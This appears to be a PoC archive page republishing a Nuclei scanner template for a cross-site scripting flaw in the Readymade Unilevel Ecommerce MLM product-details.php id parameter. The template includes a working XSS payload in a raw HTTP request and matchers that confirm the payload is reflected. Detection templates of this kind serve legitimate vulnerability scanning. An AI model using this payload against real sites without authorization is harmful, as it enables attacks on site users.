---
title: 'readymade-unilevel-xss: Readymade Unilevel Ecommerce MLM - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: i-netsolution
product: Readymade Unilevel Ecommerce MLM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/readymade-unilevel-xss.yaml
biupoc_url: https://poc.biu.life/ti/4ODSBeqVGVRb4Qg3z6LlxwCZXZyPHk-dLO_4r_InCIHmCSuYEZbFAw5Ybe6F40ClG1Da-Gj08xfsbPR4MEQyHpgw-ha9KTEQrcnk5ed9o_eDFTcm3KcCaOLeCw
references:
- https://cxsecurity.com/cwe/CWE-79
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.4
- https://wpscan.com/vulnerability/b602a0c9-9f19-425c-9d1a-6351f33fe236/
- https://cxsecurity.com/author/OoN_Boy/1/
- https://oktacron.rs/cyber-security-aggregator-history.html?dt=2024-08-02
---

# readymade-unilevel-xss: Readymade Unilevel Ecommerce MLM - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4ODSBeqVGVRb4Qg3z6LlxwCZXZyPHk-dLO_4r_InCIHmCSuYEZbFAw5Ybe6F40ClG1Da-Gj08xfsbPR4MEQyHpgw-ha9KTEQrcnk5ed9o_eDFTcm3KcCaOLeCw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Readymade Unilevel Ecommerce MLM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Readymade Unilevel Ecommerce software has xss vulnerability in product-details.php?id

## PoC

```yaml
id: readymade-unilevel-xss

info:
  name: Readymade Unilevel Ecommerce MLM - Cross-Site Scripting
  author: s4e-io
  severity: high
  description: |
    Readymade Unilevel Ecommerce software has xss vulnerability in product-details.php?id
  reference:
    - https://packetstormsecurity.com/files/179886/ReadyMade-Unilevel-Ecommerce-MLM-Blind-SQL-Injection-Cross-Site-Scripting.html
  metadata:
    vendor: i-netsolution
    product: readymade-unilevel-ecommerce
  tags: ecommerce,readymade,xss,vuln

variables:
  num1: "{{rand_int(1000, 9999)}}"

http:
  - raw:
      - |
        GET /product-details.php?id=1"><img/src/onerror=.1|alert`{{num1}}`+class={{num1}}> HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "><img/src/onerror=.1|alert`{{num1}}` class={{num1}}>", "user_login_id")'
          - 'contains(content_type, "text/html")'
          - "status_code == 200"
        condition: and
# digest: 4b0a004830460221009997a208b1c9b49ecd9ad2ba8258473c25ada36d4e85528ba5502f378cc4953a022100a569cc67101987897a61bd8e405e415f9ecdacf7991ab79dc0d2848854a6efeb:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_readymade-unilevel-xss-readymade-unilevel-ecommerce-mlm-cross-site-scripting.yaml`](../../pocs/2025/2025_readymade-unilevel-xss-readymade-unilevel-ecommerce-mlm-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/readymade-unilevel-xss.yaml
- https://cxsecurity.com/cwe/CWE-79
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.4
- https://wpscan.com/vulnerability/b602a0c9-9f19-425c-9d1a-6351f33fe236/
- https://cxsecurity.com/author/OoN_Boy/1/
- https://oktacron.rs/cyber-security-aggregator-history.html?dt=2024-08-02
